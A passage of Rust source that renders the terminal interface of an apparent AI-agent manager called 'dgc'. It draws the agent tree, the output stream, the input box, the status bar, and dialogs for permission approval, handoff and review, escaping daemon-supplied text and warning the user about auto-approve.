//! Draws an [`AppState`] with ratatui.
//!
//! Escaping: `Row.label`, stream lines, `Status.error`,
//! `ConnectionState::Disconnected` reasons, dialog errors and the archive
//! dialog's title are escaped when they are stored in the state and are drawn
//! as they are. Everything else the daemon supplies is escaped here: agent
//! titles and editor text (`escape_line`), plus the permission's summary,
//! questions and plan (in the shared layout). Ids are validated by protocol
//! types and kinds, states and providers are fixed names. Raw payloads are
//! never rendered.

use ratatui::Frame;
use ratatui::layout::{Constraint, Layout, Rect};
use ratatui::style::{Color, Modifier, Style};
use ratatui::text::{Line, Span};
use ratatui::widgets::{Block, Borders, Clear, Paragraph};

use dgc_protocol::ids::AgentId;
use dgc_protocol::model::{AgentState, Isolation, PendingPermission, ProviderKind, SendBehavior};

use super::ConnectionState;
use super::input::LineEditor;
use super::layout::{
    AUTO_APPROVE_WARNING, DIALOG_MAX_WIDTH, HANDOFF_KEYS, NARROW, PermissionKey, PermissionLayout,
    SHORTENED_WARNING, SummaryRow, TOO_SMALL, handoff_layout, panes, tail_cols, text_width,
    truncate_cols, wrap_line, wrap_text,
};
use super::state::{
    AgentField, AppState, Dialog, Focus, HandoffField, HandoffForm, NewAgentForm, NewWorkspaceForm,
    NodeId, PermissionInput, PermissionInputKind, PermissionNotice, Row, WorkspaceField,
};
use crate::output::{
    escape_line, kind_name, missing_parent_note, provider_name, short_id, state_name,
};

const ACCENT: Color = Color::Cyan;
const WARN: Color = Color::Yellow;
const DANGER: Color = Color::Red;

/// Shown in the tree pane while there is no project.
const EMPTY_TREE_HINT: &str = "no projects \u{2014} add one with: dgc project add <path>";

/// Draw the whole screen.
pub fn render(state: &AppState, frame: &mut Frame) {
    let area = frame.area();
    if area.width == 0 || area.height == 0 {
        return;
    }
    if let Some(Dialog::Workflows(board)) = &state.dialog {
        board.draw(frame);
        return;
    }
    if let Some(Dialog::Conflicts(pane)) = &state.dialog {
        render_conflicts(frame, pane);
        return;
    }
    let (tree, mut right, status) = panes(area);
    // All dialogs retain their normal layout, including permission controls.
    let zoom = state.zoom && state.dialog.is_none();
    if zoom {
        right = area;
        right.height = area.height.saturating_sub(1);
    }
    let extra = if state.focus == Focus::Input || state.selected_agent_id() == state.input_target {
        state.input.text().matches('\n').take(3).count() as u16
    } else {
        0
    };
    let input_height = 3 + extra + u16::from(state.permission_hint().is_some());
    let [stream, input] =
        Layout::vertical([Constraint::Min(0), Constraint::Length(input_height)]).areas(right);

    if !zoom {
        render_tree(state, frame, tree);
    }
    if matches!(state.dialog, Some(Dialog::Review(_))) && right.width >= 108 {
        let [chat, diff] =
            Layout::horizontal([Constraint::Percentage(42), Constraint::Percentage(58)])
                .areas(stream);
        render_stream(state, frame, chat);
        right = Rect {
            height: right.height,
            ..diff
        };
    } else {
        render_stream(state, frame, stream);
    }
    let input_cursor = render_input(state, frame, input);
    render_status(state, frame, status);

    let dialog_cursor = render_dialog(state, frame, right);
    if state.dialog.is_none() {
        if let Some(position) = input_cursor {
            frame.set_cursor_position(position);
        }
    } else if let Some(position) = dialog_cursor {
        frame.set_cursor_position(position);
    }
}

// ---- text helpers ----

/// What an editor shows in `width` columns (escaped, scrolled so the cursor
/// stays visible) and the cursor's column in it.
fn editor_view(editor: &LineEditor, width: usize) -> (String, usize) {
    let text = editor.text();
    let split = text
        .char_indices()
        .nth(editor.cursor_chars())
        .map_or(text.len(), |(i, _)| i);
    let before = tail_cols(&escape_line(&text[..split]), width.saturating_sub(1));
    let cursor = text_width(&before);
    let after = truncate_cols(&escape_line(&text[split..]), width.saturating_sub(cursor));
    (format!("{before}{after}"), cursor)
}

fn dim() -> Style {
    Style::default().add_modifier(Modifier::DIM)
}

fn bold() -> Style {
    Style::default().add_modifier(Modifier::BOLD)
}

// ---- tree ----

fn state_symbol(row: &Row) -> (char, Color) {
    if row.waiting_permission {
        return ('!', WARN);
    }
    match row.agent_state {
        Some(AgentState::Starting | AgentState::Running) => ('\u{25cf}', Color::Green),
        Some(AgentState::Idle) => ('\u{25cb}', Color::Reset),
        Some(AgentState::WaitingPermission) => ('!', WARN),
        Some(AgentState::Failed) => ('\u{2717}', DANGER),
        Some(AgentState::Stopped | AgentState::Archived) | None => ('\u{25a0}', Color::DarkGray),
    }
}

fn tree_parent_note(id: &AgentId, room: usize) -> Option<String> {
    let note = format!(" {}", missing_parent_note(id));
    if text_width(&note) <= room {
        return Some(note);
    }
    // Drop the constant prefix first so the identifying suffix fits.
    let short = short_id(id);
    let short = short.trim_start_matches(AgentId::PREFIX);
    let note = format!(" ↳ parent {short}");
    (text_width(&note) <= room).then_some(note)
}

fn tree_line(
    row: &Row,
    width: usize,
    narrow: bool,
    selected: bool,
    rate_limited: bool,
    unread: bool,
) -> Line<'static> {
    let indent = row.depth * if narrow { 1 } else { 2 };
    let mut spans = Vec::new();
    match row.agent_state {
        Some(_) => {
            let (symbol, color) = state_symbol(row);
            let symbol = symbol.to_string();
            let auto = if row.auto_approve { " [auto]" } else { "" };
            let mcp = if row.mcp { " [mcp]" } else { "" };
            let limit_marker = match (rate_limited, unread) {
                (true, true) => "⇄ • ",
                (true, false) => "⇄ ",
                (false, true) => "• ",
                _ => "",
            };
            let markers = text_width(&symbol)
                + 1
                + text_width(auto)
                + text_width(mcp)
                + text_width(limit_marker);
            let indent = indent.min(width.saturating_sub(markers + 1));
            let room = width.saturating_sub(indent + markers);
            // Leave room for the title before the optional note or provider.
            // Orphan rows need enough title to identify them without the parent.
            let title_reserve = row
                .missing_parent
                .as_ref()
                .map_or(4, |_| text_width(&row.label).clamp(4, 8));
            let note = row
                .missing_parent
                .as_ref()
                .and_then(|id| tree_parent_note(id, room.saturating_sub(title_reserve)));
            let room = room.saturating_sub(note.as_deref().map_or(0, text_width));
            let provider = row
                .provider
                .map(|p| format!("{} ", provider_name(p)))
                .filter(|p| room.saturating_sub(text_width(p)) >= title_reserve)
                .unwrap_or_default();
            let room = room.saturating_sub(text_width(&provider));
            spans.push(Span::raw(" ".repeat(indent)));
            spans.push(Span::styled(symbol, Style::default().fg(color)));
            spans.push(Span::raw(" "));
            spans.push(Span::styled(limit_marker, Style::default().fg(WARN)));
            spans.push(Span::raw(provider));
            spans.push(Span::raw(truncate_cols(&row.label, room)));
            if row.auto_approve {
                spans.push(Span::styled(auto, Style::default().fg(WARN)));
            }
            spans.push(Span::raw(mcp));
            if let Some(note) = note {
                spans.push(Span::styled(note, dim()));
            }
        }
        None => {
            let marker = if row.expanded == Some(true) {
                '\u{25be}'
            } else {
                '\u{25b8}'
            };
            let prefix = format!("{}{marker} ", " ".repeat(indent));
            let room = width.saturating_sub(text_width(&prefix)).max(1);
            spans.push(Span::raw(prefix));
            spans.push(Span::raw(truncate_cols(&row.label, room)));
        }
    }
    let line = Line::from(spans);
    if selected {
        line.style(Style::default().add_modifier(Modifier::REVERSED))
    } else {
        line
    }
}

fn focus_border(focused: bool) -> Style {
    if focused {
        Style::default().fg(ACCENT)
    } else {
        Style::default()
    }
}

fn render_tree(state: &AppState, frame: &mut Frame, area: Rect) {
    let block = Block::default()
        .borders(Borders::ALL)
        .title(" dgc ")
        .border_style(focus_border(state.focus == Focus::Tree));
    let inner = block.inner(area);
    frame.render_widget(block, area);
    let height = usize::from(inner.height);
    if height == 0 || inner.width == 0 {
        return;
    }
    let rows = state.rows();
    if rows.is_empty() {
        let hint = wrapped(EMPTY_TREE_HINT, usize::from(inner.width), dim());
        frame.render_widget(Paragraph::new(hint), inner);
        return;
    }
    let cursor = state.cursor_index();
    let offset = cursor.map_or(0, |c| (c + 1).saturating_sub(height));
    let narrow = frame.area().width < NARROW;
    let lines: Vec<Line> = rows
        .iter()
        .enumerate()
        .skip(offset)
        .take(height)
        .map(|(i, row)| {
            let limited =
                matches!(&row.node, NodeId::Agent(id) if state.rate_limit_reason(id).is_some());
            tree_line(
                row,
                usize::from(inner.width),
                narrow,
                Some(i) == cursor,
                limited,
                matches!(&row.node,NodeId::Agent(id) if state.unread.contains(id)),
            )
        })
        .collect();
    frame.render_widget(Paragraph::new(lines), inner);
}

// ---- stream ----

fn stream_title(state: &AppState, agent_id: Option<&AgentId>) -> Line<'static> {
    let Some(agent) = agent_id.and_then(|id| state.tree.agent(id)) else {
        return Line::from(" stream ");
    };
    let mut title = format!(
        " {} {} {} {} ",
        short_id(&agent.id),
        provider_name(agent.provider),
        state_name(agent.state),
        escape_line(&agent.title),
    );
    if let Some(b) = state
        .tree
        .workspace(&agent.workspace_id)
        .and_then(|w| w.branch.as_ref())
    {
        title.push_str(&format!("· {} ", escape_line(b)));
    }
    if state.stream.is_loading() {
        title.push_str("\u{b7} loading ");
    }
    let scroll = state.stream.scroll();
    if scroll > 0 {
        title.push_str(&format!("\u{b7} \u{2191}{scroll} "));
    }
    Line::from(title)
}

fn render_stream(state: &AppState, frame: &mut Frame, area: Rect) {
    let agent_id = state.stream_agent_id();
    let block = Block::default()
        .borders(Borders::ALL)
        .title(stream_title(state, agent_id.as_ref()))
        .border_style(focus_border(false));
    let inner = block.inner(area);
    frame.render_widget(block, area);
    let (width, height) = (usize::from(inner.width), usize::from(inner.height));
    if width == 0 || height == 0 {
        return;
    }
    let suggestion = agent_id.as_ref().and_then(|id| {
        let agent = state.tree.agent(id)?;
        let reason = escape_line(state.rate_limit_reason(id)?);
        let target = provider_name(agent.provider.other());
        let prefix = "rate limited (";
        let suffix = format!(") — H: hand off to {target}");
        let room = width.saturating_sub(text_width(prefix) + text_width(&suffix));
        let hint = if room > 0 {
            format!("{prefix}{}{suffix}", truncate_cols(&reason, room))
        } else {
            format!("⇄ H: hand off to {target}")
        };
        Some(Line::styled(
            truncate_cols(&hint, width),
            Style::default().fg(WARN),
        ))
    });
    let mut lines: Vec<Line> = suggestion.into_iter().collect();
    if let Some((tool, since)) = &state.stream.active_tool {
        lines.push(Line::styled(
            format!("▶ {}s · {tool}", since.elapsed().as_secs()),
            Style::default().fg(ACCENT),
        ));
    }
    let height = height.saturating_sub(lines.len());
    lines.extend(match &agent_id {
        None => vec![Line::styled(
            "select an agent (\u{2191}\u{2193}, Enter) to see its stream",
            dim(),
        )],
        Some(id) if state.stream.agent_id() != Some(id) => {
            vec![Line::styled("loading\u{2026}", dim())]
        }
        Some(_) => stream_tail(state, width, height),
    });
    frame.render_widget(Paragraph::new(lines), inner);
}

/// The last `height` wrapped rows ending at the scroll position. Only as
/// many stream lines as fit are wrapped, however long the buffer is.
fn stream_tail(state: &AppState, width: usize, height: usize) -> Vec<Line<'static>> {
    let filtered;
    let lines = if state.fold_tools {
        filtered = state
            .stream
            .lines()
            .iter()
            .zip(&state.stream.tool_lines)
            .filter(|(_, tool)| !**tool)
            .map(|(s, _)| s.clone())
            .collect();
        &filtered
    } else {
        state.stream.lines()
    };
    let end = lines.len().saturating_sub(state.stream.scroll());
    let mut rows = Vec::new();
    let mut styles = Vec::with_capacity(end);
    let mut fenced = false;
    let mut markdown = false;
    for line in lines.iter().take(end) {
        let mut body = line.trim_start();
        if line.starts_with('[') {
            fenced = false;
            markdown = false;
            if let Some((_, content)) = line.split_once("] ")
                && let Some(text) = content
                    .strip_prefix("assistant: ")
                    .or_else(|| content.strip_prefix("progress: "))
            {
                markdown = true;
                body = text;
            }
        }
        let style = if !markdown {
            Style::default()
        } else if body.starts_with("```") {
            fenced = !fenced;
            dim()
        } else if fenced {
            Style::default().fg(Color::Green)
        } else if body.starts_with('#') {
            bold().fg(Color::Cyan)
        } else if body.starts_with("- ") || body.starts_with("* ") {
            Style::default().fg(Color::Cyan)
        } else if body.starts_with("> ") {
            dim()
        } else {
            Style::default()
        };
        styles.push(style);
    }
    'collect: for (line, style) in lines.iter().zip(styles).rev() {
        for row in wrap_line(line, width).into_iter().rev() {
            rows.push(Line::styled(row, style));
            if rows.len() >= height {
                break 'collect;
            }
        }
    }
    rows.into_iter().rev().collect()
}

// ---- input ----

fn mode_name(mode: SendBehavior) -> &'static str {
    match mode {
        SendBehavior::Queue => "queue",
        SendBehavior::Steer => "steer",
        SendBehavior::Interrupt => "interrupt",
    }
}

fn input_title(state: &AppState) -> Line<'static> {
    let mut spans = vec![Span::raw(" send: ")];
    for (i, mode) in [
        SendBehavior::Queue,
        SendBehavior::Steer,
        SendBehavior::Interrupt,
    ]
    .into_iter()
    .enumerate()
    {
        if i > 0 {
            spans.push(Span::raw("\u{2502}"));
        }
        let style = if mode == state.send_mode {
            Style::default().add_modifier(Modifier::REVERSED | Modifier::BOLD)
        } else {
            dim()
        };
        spans.push(Span::styled(mode_name(mode), style));
    }
    spans.push(Span::raw(" "));
    if let Some(target) = state.input_target()
        && (state.focus == Focus::Input || state.selected_agent_id().as_ref() == Some(&target.id))
    {
        spans.push(Span::raw(format!(
            "\u{2192} {} {} ",
            short_id(&target.id),
            truncate_cols(&escape_line(&target.title), 24)
        )));
    }
    if state.input_target_missing() {
        spans.push(Span::styled(
            "\u{b7} no target \u{2014} select an agent ",
            Style::default().fg(DANGER).add_modifier(Modifier::BOLD),
        ));
    }
    Line::from(spans)
}

/// Draws the input box; returns where the terminal cursor belongs.
fn render_input(state: &AppState, frame: &mut Frame, area: Rect) -> Option<(u16, u16)> {
    let focused = state.focus == Focus::Input;
    let block = Block::default()
        .borders(Borders::ALL)
        .title(input_title(state))
        .border_style(focus_border(focused));
    let inner = block.inner(area);
    frame.render_widget(block, area);
    if inner.width == 0 || inner.height == 0 {
        return None;
    }
    let mut lines = Vec::new();
    if let Some(hint) = state.permission_hint() {
        lines.push(Line::styled(
            truncate_cols(hint, usize::from(inner.width)),
            Style::default()
                .fg(Color::Black)
                .bg(WARN)
                .add_modifier(Modifier::BOLD),
        ));
    }
    let mut text_row = lines.len();
    let prompt = "> ";
    let room = usize::from(inner.width).saturating_sub(prompt.len());
    let mut cursor = 0;
    // The draft belongs to `input_target`: another selection shows none.
    let own_draft = focused || state.selected_agent_id() == state.input_target;
    if (state.input.is_empty() || !own_draft) && !focused {
        lines.push(Line::styled(
            "> press i to type to the selected agent",
            dim(),
        ));
    } else {
        let (current, rows) = state
            .input
            .visible_lines(usize::from(inner.height).saturating_sub(text_row));
        text_row += current;
        for (i, row) in rows.iter().enumerate() {
            let (view, col) = editor_view(row, room);
            if current == i {
                cursor = col;
            }
            let marker = if current == i { prompt } else { "  " };
            lines.push(Line::from(format!("{marker}{view}")));
        }
    }
    frame.render_widget(Paragraph::new(lines), inner);
    let row = u16::try_from(text_row).ok()?;
    if !focused || row >= inner.height {
        return None;
    }
    let col = u16::try_from(prompt.len() + cursor).ok()?;
    Some((inner.x + col.min(inner.width - 1), inner.y + row))
}

// ---- status bar ----

fn render_status(state: &AppState, frame: &mut Frame, area: Rect) {
    let mut spans = Vec::new();
    if crate::endpoint::remote() {
        spans.push(Span::styled("REMOTE ", Style::default().fg(WARN)));
    }
    if state.zoom && state.dialog.is_none() {
        spans.push(Span::raw("zoom [z] "));
    }
    match &state.status.connection {
        ConnectionState::Connected => spans.push(Span::raw("daemon ok")),
        ConnectionState::Disconnected { reason } => spans.push(Span::styled(
            format!("daemon disconnected: {reason}"),
            Style::default().fg(DANGER).add_modifier(Modifier::BOLD),
        )),
        ConnectionState::Reconnecting => spans.push(Span::styled(
            "connecting to daemon\u{2026}",
            Style::default().fg(WARN),
        )),
    }
    spans.push(Span::raw(format!(" \u{b7} {} agents", state.agent_count())));
    let waiting = state.permission_count();
    let waiting_style = if waiting > 0 {
        Style::default().fg(WARN).add_modifier(Modifier::BOLD)
    } else {
        Style::default()
    };
    spans.push(Span::raw(" \u{b7} "));
    spans.push(Span::styled(
        if state.permissions_ready {
            let (mut questions, mut plans) = (0, 0);
            for p in &state.permissions {
                match p.kind {
                    dgc_protocol::model::PermissionKind::Question => questions += 1,
                    dgc_protocol::model::PermissionKind::Plan => plans += 1,
                    _ => {}
                }
            }
            format!(
                "pending: approvals {}  questions {questions}  plans {plans}",
                waiting - questions - plans
            )
        } else {
            "permissions unknown".to_owned()
        },
        waiting_style,
    ));
    if let Some(error) = &state.status.error {
        spans.push(Span::raw(" \u{b7} "));
        spans.push(Span::styled(error.clone(), Style::default().fg(DANGER)));
    }
    if let Some(notice) = &state.status.notice {
        spans.push(Span::raw(" \u{b7} "));
        spans.push(Span::styled(notice.clone(), Style::default().fg(ACCENT)));
    }
    let hints = match state.focus {
        Focus::Tree => {
            "\u{2191}\u{2193} move  ? commands  Enter open  i type  ! attention  n agent  B runs  G workflows  W conflicts  D diff  w workspace  p permission  \
             H handoff  x stop  r resume  A archive  R refresh  Tab mode  q quit"
        }
        Focus::Input => "Enter send  Tab mode  PgUp/PgDn scroll  Esc back",
        Focus::Dialog => "",
    };
    if let Some(hint) = state.permission_hint() {
        spans.push(Span::raw("  "));
        spans.push(Span::styled(hint, Style::default().fg(WARN)));
    } else if !hints.is_empty() {
        spans.push(Span::raw("  \u{2502}  "));
        spans.push(Span::styled(hints, dim()));
    }
    frame.render_widget(Paragraph::new(Line::from(spans)), area);
}

// ---- dialogs ----

/// What a dialog builder returns: the lines and the (row, column) of the
/// cursor inside them, if a text field has focus.
struct DialogBody {
    title: &'static str,
    border: Color,
    lines: Vec<Line<'static>>,
    cursor: Option<(usize, usize)>,
}

fn render_dialog(state: &AppState, frame: &mut Frame, pane: Rect) -> Option<(u16, u16)> {
    let dialog = state.dialog.as_ref()?;
    if pane.width < 3 || pane.height < 3 {
        return None;
    }
    let area = frame.area();
    let mut width = pane.width.min(DIALOG_MAX_WIDTH);
    let mut max_inner_height = usize::from(pane.height - 2);
    let inner_width = usize::from(width - 2);
    let body = match dialog {
        Dialog::Permission {
            permission,
            draft,
            input,
            sending,
            scroll,
            seen_end,
            ..
        } => {
            let layout = state.permission_layout((area.width, area.height))?;
            width = layout.dialog_width;
            max_inner_height = layout.max_inner_height;
            permission_body(
                state,
                permission,
                &PermissionView {
                    sending: *sending,
                    armed: state.permissions_ready && dialog.permission_armed(),
                    scroll: *scroll,
                    seen_end: *seen_end,
                    answered: draft.complete(),
                    input: input.as_ref(),
                },
                &layout,
            )
        }
        Dialog::PermissionNotice(notice) => DialogBody {
            title: match notice {
                PermissionNotice::Loading(_) | PermissionNotice::LoadFailed => "Permission detail",
                _ => "Permission resolved",
            },
            border: Color::Yellow,
            lines: wrapped(
                match notice {
                    PermissionNotice::Loading(_) => "Loading details — Esc to close",
                    PermissionNotice::LoadFailed => {
                        "Cannot load details — press Esc, then p to retry"
                    }
                    PermissionNotice::ResolvedElsewhere => {
                        "This request was resolved elsewhere — press Esc"
                    }
                    PermissionNotice::DenialSent => "Denial sent — press Esc",
                },
                inner_width,
                Style::default(),
            ),
            cursor: None,
        },
        Dialog::Attention {
            rows,
            selected,
            loading,
            error,
        } => {
            let mut lines = vec![Line::from("↑↓ select   Enter go to agent   Esc close")];
            if !state.permissions_ready {
                lines.push(Line::from("Pending requests unknown"));
            }
            if let Some(message) = error {
                lines.push(Line::from(message.clone()));
            } else if loading.is_some() {
                lines.push(Line::from("Loading attention…"));
            } else if rows.is_empty() {
                lines.push(Line::from("No items need attention"));
            }
            let visible = max_inner_height.saturating_sub(lines.len());
            let start = (*selected + 1).saturating_sub(visible);
            for (i, (_, row)) in rows.iter().enumerate().skip(start).take(visible) {
                lines.push(if i == *selected {
                    Line::styled(format!("> {row}"), Style::default().fg(ACCENT))
                } else {
                    Line::from(format!("  {row}"))
                });
            }
            DialogBody {
                title: "Attention",
                border: ACCENT,
                lines,
                cursor: None,
            }
        }
        Dialog::Desk(form) => {
            let (input, x) = editor_view(&form.input, inner_width.saturating_sub(2));
            let logs = matches!(
                form.action,
                super::desk::Action::Results(_)
                    | super::desk::Action::Files(super::files::Page::Image(..))
            );
            let mut lines = vec![Line::styled(form.label(), bold())];
            if !logs {
                lines.push(Line::from(format!("> {input}")));
            }
            if let Some(msg) = &form.notice {
                lines.push(Line::styled(msg.clone(), Style::default().fg(WARN)))
            }
            if form.pending.is_some() {
                lines.push(Line::from("Waiting…"));
            }
            let visible = max_inner_height.saturating_sub(lines.len());
            let start = (form.selected + 1).saturating_sub(visible);
            for (i, (_, text)) in form
                .rows()
                .into_iter()
                .enumerate()
                .skip(start)
                .take(visible)
            {
                let text: String = text.chars().skip(form.offset).collect();
                lines.push(if i == form.selected {
                    Line::styled(format!("› {text}"), Style::default().fg(ACCENT))
                } else if form.anchor.is_some_and(|start| {
                    (start.min(form.selected)..=start.max(form.selected)).contains(&i)
                }) {
                    Line::styled(format!("│ {text}"), Style::default().fg(WARN))
                } else if matches!(
                    form.action,
                    super::desk::Action::Files(super::files::Page::Code { .. })
                ) && form.offset == 0
                {
                    let code = text.get(7..).unwrap_or_default().trim_start();
                    let style = if ["//", "#", "--"].iter().any(|p| code.starts_with(p)) {
                        dim()
                    } else if matches!(
                        code.split_whitespace().next(),
                        Some(
                            "fn" | "pub"
                                | "struct"
                                | "impl"
                                | "class"
                                | "def"
                                | "function"
                                | "export"
                                | "enum"
                                | "type"
                                | "use"
                                | "import"
                        )
                    ) {
                        Style::default().fg(Color::Green)
                    } else {
                        Style::default()
                    };
                    Line::styled(format!("  {text}"), style)
                } else {
                    Line::from(format!("  {text}"))
                });
            }
            DialogBody {
                title: "Development · Esc close",
                border: ACCENT,
                lines,
                cursor: (!logs).then_some((1, x + 2)),
            }
        }
        Dialog::Review(pane) => review_body(pane, inner_width, max_inner_height),
        Dialog::Conflicts(_) | Dialog::Workflows(_) => return None,
        Dialog::Runs(browser) => runs_body(browser, inner_width, max_inner_height),
        Dialog::Handoff(form) => handoff_body(state, form, (area.width, area.height)),
        Dialog::NewAgent(form) => agent_body(form, inner_width),
        Dialog::NewWorkspace(form) => workspace_body(form, inner_width),
        Dialog::ConfirmArchive { title, .. } => archive_body(title, inner_width),
    };
    let height = u16::try_from(body.lines.len().min(max_inner_height) + 2).unwrap_or(pane.height);
    let area = Rect {
        x: pane.x + (pane.width - width) / 2,
        y: pane.y + (pane.height - height) / 2,
        width,
        height,
    };
    let block = Block::default()
        .borders(Borders::ALL)
        .title(body.title)
        .border_style(Style::default().fg(body.border));
    let inner = block.inner(area);
    frame.render_widget(Clear, area);
    frame.render_widget(block, area);
    frame.render_widget(Paragraph::new(body.lines), inner);
    let (row, col) = body.cursor?;
    let row = u16::try_from(row).ok()?;
    if row >= inner.height {
        return None;
    }
    let col = u16::try_from(col).ok()?;
    Some((
        inner.x + col.min(inner.width.saturating_sub(1)),
        inner.y + row,
    ))
}

fn wrapped(text: &str, width: usize, style: Style) -> Vec<Line<'static>> {
    wrap_text(text, width)
        .into_iter()
        .map(|row| Line::styled(row, style))
        .collect()
}

/// What the dialog state says about the permission being shown.
struct PermissionView<'a> {
    sending: bool,
    armed: bool,
    scroll: usize,
    seen_end: bool,
    answered: bool,
    input: Option<&'a PermissionInput>,
}

fn legend_lines(layout: &PermissionLayout, view: &PermissionView<'_>) -> Vec<Line<'static>> {
    if view.sending {
        return vec![Line::styled(
            "sending answer\u{2026}",
            Style::default().fg(WARN),
        )];
    }
    layout
        .legend_rows
        .iter()
        .map(|row| {
            let mut spans = Vec::new();
            for (i, &item) in row.iter().enumerate() {
                if i > 0 {
                    spans.push(Span::raw("  "));
                }
                let enabled = match item {
                    PermissionKey::Allow | PermissionKey::Session => view.armed && view.seen_end,
                    PermissionKey::Answer => view.armed && view.seen_end && view.answered,
                    PermissionKey::Close | PermissionKey::CancelInput => true,
                    _ => view.armed,
                };
                spans.push(Span::styled(
                    item.label(),
                    if enabled { bold() } else { dim() },
                ));
            }
            Line::from(spans)
        })
        .collect()
}

fn permission_body(
    state: &AppState,
    permission: &PendingPermission,
    view: &PermissionView<'_>,
    layout: &PermissionLayout,
) -> DialogBody {
    let width = layout.inner_width;
    let hint = if !state.permissions_ready {
        Line::styled("waiting for permission refresh", Style::default().fg(WARN))
    } else if view.armed {
        Line::raw("")
    } else {
        Line::styled("keys enabled shortly", Style::default().fg(WARN))
    };
    let mut lines = Vec::new();
    if layout.too_small {
        // Nothing of the summary fits next to the legend: say so, keep the
        // way to refuse, and never offer allow.
        lines.extend(wrapped(
            if view.input.is_some() {
                "window too small — enlarge or [Esc] cancel editing"
            } else {
                TOO_SMALL
            },
            width,
            Style::default().fg(DANGER).add_modifier(Modifier::BOLD),
        ));
        if !view.armed {
            lines.push(hint);
        }
        lines.extend(legend_lines(layout, view));
        lines.truncate(layout.max_inner_height);
        return DialogBody {
            title: " Permission ",
            border: WARN,
            lines,
            cursor: None,
        };
    }
    let who = match state.tree.agent(&permission.agent_id) {
        Some(agent) => format!(
            "agent: {}  {}  {}",
            short_id(&agent.id),
            provider_name(agent.provider),
            escape_line(&agent.title)
        ),
        None => format!("agent: {}  (unknown)", short_id(&permission.agent_id)),
    };
    // One row: the id and provider come first, a long title is cut.
    lines.push(Line::styled(truncate_cols(&who, width), bold()));
    lines.push(
        if state.stream_agent_id().as_ref() == Some(&permission.agent_id) {
            Line::raw("")
        } else {
            Line::styled("(not the selected agent)", Style::default().fg(WARN))
        },
    );
    lines.push(Line::raw(truncate_cols(
        &format!("kind: {}", kind_name(permission.kind)),
        width,
    )));

    let scroll = view.scroll.min(layout.max_scroll());
    let end = (scroll + layout.visible_rows).min(layout.rows.len());
    lines.extend(layout.rows[scroll..end].iter().map(summary_line));

    lines.push(hint);
    if layout.overflows {
        let (text, style) = if view.seen_end {
            (
                format!("rows {}\u{2013}{end} of {}", scroll + 1, layout.rows.len()),
                dim(),
            )
        } else {
            (
                layout.scroll_indicator(scroll + 1, end),
                Style::default().fg(WARN),
            )
        };
        lines.extend(wrapped(&text, width, style));
    }
    if layout.shortened_rows > 0 {
        lines.extend(wrapped(
            SHORTENED_WARNING,
            width,
            Style::default().fg(DANGER).add_modifier(Modifier::BOLD),
        ));
    }
    let cursor = view
        .input
        .map(|input| {
            let label = match input.kind {
                PermissionInputKind::Other => "Other: ",
                PermissionInputKind::Reason => "Reason: ",
            };
            let (value, col) = editor_view(&input.editor, width.saturating_sub(text_width(label)));
            let row = lines.len();
            lines.push(Line::from(vec![
                Span::styled(label, bold()),
                Span::raw(value),
            ]));
            (row, text_width(label) + col)
        })
        .filter(|_| !view.sending);
    lines.extend(legend_lines(layout, view));
    DialogBody {
        title: " Permission ",
        border: WARN,
        lines,
        cursor,
    }
}

fn summary_line(row: &SummaryRow) -> Line<'static> {
    let gutter = if row.soft {
        Span::styled("↪", dim())
    } else {
        Span::raw(" ")
    };
    Line::from(vec![gutter, Span::raw(row.text.clone())])
}

fn handoff_body(state: &AppState, form: &HandoffForm, size: (u16, u16)) -> DialogBody {
    let preview = form.preview.as_deref().unwrap_or_default();
    let auto_approve = form.auto_approve_mode();
    let layout = handoff_layout(size, preview, auto_approve);
    let width = layout.width;
    let mut lines = Vec::new();
    if auto_approve {
        lines.extend(wrapped(
            AUTO_APPROVE_WARNING,
            width,
            Style::default().fg(DANGER).add_modifier(Modifier::BOLD),
        ));
    }
    let source = state
        .tree
        .agent(&form.agent_id)
        .map(|agent| escape_line(&agent.title));
    let source = format!(
        "  {:<9}{} {}",
        "source",
        short_id(&form.agent_id),
        source.as_deref().unwrap_or_default()
    );
    lines.push(Line::raw(truncate_cols(&source, width)));
    let profile = form
        .selected_profile()
        .map_or("(none)".to_owned(), |profile| {
            let name = escape_line(&profile.name);
            profile.model.as_ref().map_or(name.clone(), |model| {
                format!("{name} ({})", escape_line(model))
            })
        });
    for (field, label, value, hint) in [
        (
            HandoffField::Provider,
            "target",
            provider_name(form.provider),
            "Tab",
        ),
        (
            HandoffField::Profile,
            "profile",
            profile.as_str(),
            "Tab/Shift-Tab",
        ),
    ] {
        let focused = field == form.field;
        let marker = if focused { "> " } else { "  " };
        let row = format!("{marker}{label:<9}{value}  ({hint})");
        lines.push(Line::styled(
            truncate_cols(&row, width),
            if focused { bold() } else { Style::default() },
        ));
    }
    let mode_focused = !form.submitting && form.field == HandoffField::Mode;
    let (mode, col) = field_line(
        "mode",
        &form.mode,
        mode_focused,
        "(provider default)",
        width,
    );
    let cursor = mode_focused.then_some((lines.len(), col));
    lines.push(mode);

    let scroll = form.scroll.min(layout.max_scroll());
    let end = scroll + layout.visible_rows;
    let message = if form.submitting {
        "creating…".to_owned()
    } else if let Some(error) = &form.error {
        error.clone()
    } else if form.preview_failed {
        "preview unavailable".to_owned()
    } else if form.preview_changed {
        "the state changed — review the new preview".to_owned()
    } else if form.preview.is_none() {
        "loading preview…".to_owned()
    } else if layout.visible_rows == 0 {
        "window too small — enlarge or Esc".to_owned()
    } else if form.ticks_until_armed > 0 {
        "keys enabled shortly".to_owned()
    } else {
        format!("Preview  {}–{end} of {}", scroll + 1, layout.rows.len())
    };
    let status_style = if form.error.is_some() {
        Style::default().fg(DANGER)
    } else {
        dim()
    };
    lines.push(Line::styled(truncate_cols(&message, width), status_style));
    if form.preview.is_some() {
        lines.extend(layout.rows[scroll..end].iter().map(summary_line));
    } else if form.preview_changed && form.error.is_none() && !form.preview_failed {
        lines.push(Line::styled("loading preview…", dim()));
    }
    let keys = if form.preview.is_some() && !form.submitting && layout.visible_rows != 0 {
        HANDOFF_KEYS
    } else {
        "Esc cancel  ↑↓ field"
    };
    lines.extend(wrapped(keys, width, dim()));
    lines.truncate(layout.height);
    DialogBody {
        title: " Handoff ",
        border: ACCENT,
        lines,
        cursor,
    }
}

/// `label: value` rows for one editor field; returns the cursor column when
/// `focused`.
pub(super) fn field_line(
    label: &str,
    editor: &LineEditor,
    focused: bool,
    placeholder: &str,
    width: usize,
) -> (Line<'static>, usize) {
    let marker = if focused { "> " } else { "  " };
    let prefix = format!("{marker}{label:<9}");
    let room = width.saturating_sub(prefix.len());
    let (view, cursor) = editor_view(editor, room);
    let value = if editor.is_empty() {
        Span::styled(truncate_cols(placeholder, room), dim())
    } else {
        Span::raw(view)
    };
    let style = if focused { bold() } else { Style::default() };
